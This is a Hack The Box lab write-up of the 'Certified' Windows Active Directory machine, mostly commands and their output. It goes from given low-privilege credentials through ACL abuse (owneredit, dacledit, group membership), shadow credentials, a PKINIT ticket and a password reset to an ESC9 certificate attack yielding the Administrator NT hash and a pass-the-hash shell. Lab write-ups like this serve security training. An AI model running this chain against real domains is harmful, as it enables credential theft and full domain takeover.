---
title: 'HTB Certified: Windows AD Machine Writeup'
description: 'HTB Certified writeup: starting judith.mader/judith09 credentials, RustScan/nmap/dig/SMB, BloodHound, owneredit, dacledit, AddGroupMember, bloodyAD shadow credentials, PKINIT gettgtpkinit, management_svc shell, ca_operator password change and certipy-ad ESC9 to root.'
date: 2025-11-05
last_modified_at: 2025-11-05
categories:
- Walkthroughs
tags:
- htb
- walkthrough
- windows
- active-directory
- certipy-ad
- esc9
- bloodhound
- owneredit
- dacledit
- medium
author: Nab6eel
layout: post
image: /assets/img/posts/certified/cover.png
target_type: Machine
os: Windows
difficulty: Medium
---

Medium/Windows

Machine Information

As is common in Windows pentests, you will start the Certified box with credentials for the following account: Username: judith.mader Password: judith09

# RustScan

```
rustscan -a 10.129.231.186 -- -sCV -T4 -A
```

```
Open 10.129.231.186:53
Open 10.129.231.186:88
Open 10.129.231.186:135
Open 10.129.231.186:139
Open 10.129.231.186:389
Open 10.129.231.186:445
Open 10.129.231.186:464
Open 10.129.231.186:593
Open 10.129.231.186:636
Open 10.129.231.186:3268
Open 10.129.231.186:3269
Open 10.129.231.186:5985
Open 10.129.231.186:9389
```

# Nmap

```
PORT     STATE SERVICE               VERSION
53/tcp   open  domain                Simple DNS Plus
88/tcp   open  kerberos-sec          Microsoft Windows Kerberos (server time: 2025-11-05 04:35:00Z)
135/tcp  open  msrpc                 Microsoft Windows RPC
139/tcp  open  netbios-ssn           Microsoft Windows netbios-ssn
389/tcp  open  ldap                  Microsoft Windows Active Directory LDAP (Domain: certified.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http            Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldapssl?
3268/tcp open  ldap                  Microsoft Windows Active Directory LDAP (Domain: certified.htb0., Site: Default-First-Site-Name)
3269/tcp open  ssl/globalcatLDAPssl?
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.certified.htb, DNS:certified.htb, DNS:CERTIFIED
| Not valid before: 2025-06-11T21:05:29
|_Not valid after:  2105-05-23T21:05:29
5985/tcp open  http                  Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2025-11-05T04:35:50
|_  start_date: N/A
|_clock-skew: 7h00m00s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 385.17 seconds
```

# Dig

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ dig @10.129.231.186 any certified.htb
;; Connection to 10.129.231.186#53(10.129.231.186) for certified.htb failed: timed out.
;; no servers could be reached

; <<>> DiG 9.20.15-1-Debian <<>> @10.129.231.186 any certified.htb
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 64312
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 3, AUTHORITY: 0, ADDITIONAL: 2

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 4000
;; QUESTION SECTION:
;certified.htb.                 IN      ANY

;; ANSWER SECTION:
certified.htb.          600     IN      A       10.129.231.186
certified.htb.          3600    IN      NS      dc01.certified.htb.
certified.htb.          3600    IN      SOA     dc01.certified.htb. hostmaster.certified.htb. 184 900 600 86400 3600

;; ADDITIONAL SECTION:
dc01.certified.htb.     3600    IN      A       10.129.231.186

;; Query time: 311 msec
;; SERVER: 10.129.231.186#53(10.129.231.186) (TCP)
;; WHEN: Tue Nov 04 16:30:18 EST 2025
;; MSG SIZE  rcvd: 140
```

# SMB

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ nxc smb certified.htb -u judith.mader -p judith09
SMB         10.129.231.186  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:certified.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.186  445    DC01             [+] certified.htb\judith.mader:judith09
```

### Shares and Users

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ nxc smb certified.htb -u judith.mader -p judith09 --shares
SMB         10.129.231.186  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:certified.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.186  445    DC01             [+] certified.htb\judith.mader:judith09
SMB         10.129.231.186  445    DC01             [*] Enumerated shares
SMB         10.129.231.186  445    DC01             Share           Permissions     Remark
SMB         10.129.231.186  445    DC01             -----           -----------     ------
SMB         10.129.231.186  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.231.186  445    DC01             C$                              Default share
SMB         10.129.231.186  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.231.186  445    DC01             NETLOGON        READ            Logon server share
SMB         10.129.231.186  445    DC01             SYSVOL          READ            Logon server share
```

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ nxc smb certified.htb -u judith.mader -p judith09 --users
SMB         10.129.231.186  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:certified.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.186  445    DC01             [+] certified.htb\judith.mader:judith09
SMB         10.129.231.186  445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.129.231.186  445    DC01             Administrator                 2024-05-13 14:53:16 0       Built-in account for administering the computer/domain
SMB         10.129.231.186  445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.129.231.186  445    DC01             krbtgt                        2024-05-13 15:02:51 0       Key Distribution Center Service Account
SMB         10.129.231.186  445    DC01             judith.mader                  2024-05-14 19:22:11 0
SMB         10.129.231.186  445    DC01             management_svc                2024-05-13 15:30:51 0
SMB         10.129.231.186  445    DC01             ca_operator                   2024-05-13 15:32:03 0
SMB         10.129.231.186  445    DC01             alexander.huges               2024-05-14 16:39:08 0
SMB         10.129.231.186  445    DC01             harry.wilson                  2024-05-14 16:39:37 0
SMB         10.129.231.186  445    DC01             gregory.cameron               2024-05-14 16:40:05 0
SMB         10.129.231.186  445    DC01             [*] Enumerated 9 local users: CERTIFIED
```

# BloodHound

```
rusthound -d certified.htb -u 'judith.mader' -p 'judith09' --zip
```

![Certified](/assets/img/posts/certified/image.png)

![Certified](/assets/img/posts/certified/image_1.png)

![Certified](/assets/img/posts/certified/image_2.png)

- JUDITH have WriteOver Managment Group

- Management have GenericWrite over Management_svc

- Management_svc is member of RemoteAuthetication group So the we can login with Account

- Management_svc have GenericALL over CA_OPERATOR

### Owneredit

This will make us the owner of the account

```
 impacket-owneredit -action write -new-owner 'judith.mader' -target 'management' -dc-ip 10.129.231.186 'certified.htb/judith.mader':'judith09'
```

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ impacket-owneredit -action write -new-owner 'judith.mader' -target 'management' -dc-ip 10.129.231.186 'certified.htb/judith.mader':'judith09'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Current owner information below
[*] - SID: S-1-5-21-729746778-2675978091-3820388244-512
[*] - sAMAccountName: Domain Admins
[*] - distinguishedName: CN=Domain Admins,CN=Users,DC=certified,DC=htb
[*] OwnerSid modified successfully!
```

### dacledit

After we become over of the accout will intiate permissions on the account

```
impacket-dacledit -action 'write' -rights 'FullControl' -principal 'judith.mader' -target 'management' 'certified.htb'/'judith.mader':'judith09'
```

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ impacket-dacledit -action 'write' -rights 'FullControl' -principal 'judith.mader' -target 'management' 'certified.htb'/'judith.mader':'judith09'
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] DACL backed up to dacledit-20251104-173429.bak
[*] DACL modified successfully!
```

### AddGroupMember

We will add our self to the Group

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ bloodyAD --host 10.129.231.186 -d certified.htb -u 'judith.mader' -p 'judith09' add groupMember 'management' 'judith.mader'

[+] judith.mader added to management
```

### Shadow Attack

```
bloodyAD --host 10.129.231.186 -d certified.htb -u 'judith.mader' -p 'judith09' add shadowCredentials 'management_svc'
```

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ bloodyAD --host 10.129.231.186 -d certified.htb -u 'judith.mader' -p 'judith09' add shadowCredentials 'management_svc'

[+] KeyCredential generated with following sha256 of RSA key: 948b721318b158b1ec1acb9136f423522648de7b04433b92332698cbd435b011
No outfile path was provided. The certificate(s) will be stored with the filename: E92CbnCJ
[+] Saved PEM certificate at path: E92CbnCJ_cert.pem
[+] Saved PEM private key at path: E92CbnCJ_priv.pem
A TGT can now be obtained with https://github.com/dirkjanm/PKINITtools
Run the following command to obtain a TGT:
python3 PKINITtools/gettgtpkinit.py -cert-pem E92CbnCJ_cert.pem -key-pem E92CbnCJ_priv.pem certified.htb/management_svc E92CbnCJ.ccache
```

### Kerbros Ticket

```
faketime "$(sudo ntpdate -q certified.htb | cut -d ' ' -f 1,2)" python3 /usr/local/bin/PKINITtools/gettgtpkinit.py -cert-pem E92CbnCJ_cert.pem -key-pem E92CbnCJ_priv.pem certified.htb/management_svc E92CbnCJ.ccache
```

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ faketime "$(sudo ntpdate -q certified.htb | cut -d ' ' -f 1,2)" python3 /usr/local/bin/PKINITtools/gettgtpkinit.py -cert-pem E92CbnCJ_cert.pem -key-pem E92CbnCJ_priv.pem certified.htb/management_svc E92CbnCJ.ccache
2025-11-05 01:33:19,667 minikerberos INFO     Loading certificate and key from file
INFO:minikerberos:Loading certificate and key from file
2025-11-05 01:33:19,683 minikerberos INFO     Requesting TGT
INFO:minikerberos:Requesting TGT
2025-11-05 01:33:35,169 minikerberos INFO     AS-REP encryption key (you might need this later):
INFO:minikerberos:AS-REP encryption key (you might need this later):
2025-11-05 01:33:35,169 minikerberos INFO     6a10c1ad28c16b7ae616c31b818a9a9d067a2ef2fcaea4b7efaf4dbcd61ce9cc
INFO:minikerberos:6a10c1ad28c16b7ae616c31b818a9a9d067a2ef2fcaea4b7efaf4dbcd61ce9cc
2025-11-05 01:33:35,173 minikerberos INFO     Saved TGT to file
INFO:minikerberos:Saved TGT to file

┌──(kali㉿kali)-[~/htb/certified]
└─$ export KRB5CCNAME=E92CbnCJ.ccache
```

### Created a conf file

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ nxc smb certified.htb --generate-krb5-file krb5.conf
SMB         10.129.231.186  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:certified.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.231.186  445    DC01             [+] krb5 conf saved to: krb5.conf
SMB         10.129.231.186  445    DC01             [+] Run the following command to use the conf file: export KRB5_CONFIG=krb5.conf
```

# User.txt

### Shell as management_svc

```
faketime "$(sudo ntpdate -q certified.htb | cut -d ' ' -f 1,2)" evil-winrm -i dc01.certified.htb -r certified.htb

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\management_svc\Documents>
```

### Change Password of ca_operator

![Certified](/assets/img/posts/certified/image_3.png)

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ faketime "$(sudo ntpdate -q dc01.certified.htb | cut -d ' ' -f 1,2)" bloodyAD --host dc01.certified.htb -d certified.htb -k set password 'ca_operator' 'Password123!'

[sudo] password for kali:
[+] Password changed successfully!
```

![Certified](/assets/img/posts/certified/image_4.png)

- The user is in group of CERTIFICATE SERVICE DCOM ACCESS

## Check vulnerable certificates

```
certipy-ad find -u 'ca_operator' -p 'Password123!' -dc-ip "$IP" -vulnerable -enabled
```

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ certipy-ad find -u 'ca_operator' -p 'Password123!' -dc-ip "$IP" -vulnerable -enabled
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 15 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'certified-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'certified-DC01-CA'
[*] Checking web enrollment for CA 'certified-DC01-CA' @ 'DC01.certified.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20251105092306_Certipy.txt'
[*] Wrote text output to '20251105092306_Certipy.txt'
[*] Saving JSON output to '20251105092306_Certipy.json'
[*] Wrote JSON output to '20251105092306_Certipy.json'
```

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ cat 20251105092306_Certipy.txt
Certificate Authorities
  0
    CA Name                             : certified-DC01-CA
    DNS Name                            : DC01.certified.htb
    Certificate Subject                 : CN=certified-DC01-CA, DC=certified, DC=htb
    Certificate Serial Number           : 36472F2C180FBB9B4983AD4D60CD5A9D
    Certificate Validity Start          : 2024-05-13 15:33:41+00:00
    Certificate Validity End            : 2124-05-13 15:43:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : CERTIFIED.HTB\Administrators
      Access Rights
        ManageCa                        : CERTIFIED.HTB\Administrators
                                          CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        ManageCertificates              : CERTIFIED.HTB\Administrators
                                          CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Enroll                          : CERTIFIED.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : CertifiedAuthentication
    Display Name                        : Certified Authentication
    Certificate Authorities             : certified-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : PublishToDs
                                          AutoEnrollment
                                          NoSecurityExtension
    Extended Key Usage                  : Server Authentication
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1000 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2024-05-13T15:48:52+00:00
    Template Last Modified              : 2024-05-13T15:55:20+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : CERTIFIED.HTB\operator ca
                                          CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : CERTIFIED.HTB\Administrator
        Full Control Principals         : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Write Owner Principals          : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Write Dacl Principals           : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
        Write Property Enroll           : CERTIFIED.HTB\Domain Admins
                                          CERTIFIED.HTB\Enterprise Admins
    [+] User Enrollable Principals      : CERTIFIED.HTB\operator ca
    [!] Vulnerabilities
      ESC9                              : Template has no security extension.
    [*] Remarks
      ESC9                              : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

# ESC9

https://angelica.gitbook.io/hacktricks/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ faketime "$(sudo ntpdate -q dc01.certified.htb | cut -d ' ' -f 1,2)" bloodyAD --host dc01.certified.htb -d certified.htb -k set password 'ca_operator' 'Password123!'
[+] Password changed successfully
```

First we need to change password, Which we already done

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ faketime "$(sudo ntpdate -q dc01.certified.htb | cut -d ' ' -f 1,2)" certipy-ad account update -k -user ca_operator -upn Administrator -dc-ip 10.129.231.186 -target dc01.certified.htb
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_operator':
    userPrincipalName                   : Administrator
[*] Successfully updated 'ca_operator'
```

Now impersonate as Administrator

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ certipy-ad req -username ca_operator@certified.htb -p 'Password123!' -ca certified-DC01-CA -template CertifiedAuthentication
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: CERTIFIED.HTB.
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 5
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

Use pfx file getting ntlm hash

```
┌──(kali㉿kali)-[~/htb/certified]
└─$ faketime "$(sudo ntpdate -q dc01.certified.htb | cut -d ' ' -f 1,2)" certipy-ad auth -pfx administrator.pfx -domain certified.htb -dc-ip 10.129.231.186
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator'
[*] Using principal: 'administrator@certified.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@certified.htb': aad3b435b51404eeaad3b435b51404ee:0d5b49608bbce1751f708748f67e2d34
```

# Root.txt

```
──(kali㉿kali)-[~/htb/certified]
└─$ evil-winrm -i dc01.certified.htb -u administrator -H 0d5b49608bbce1751f708748f67e2d34

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

PWNED

Summary:

- Starting credentials: judith.mader / judith09.

- management_svc and ca_operator were escalated to; ca_operator was changed to Password123! and used with certipy-ad ESC9 to obtain root (PWNED).
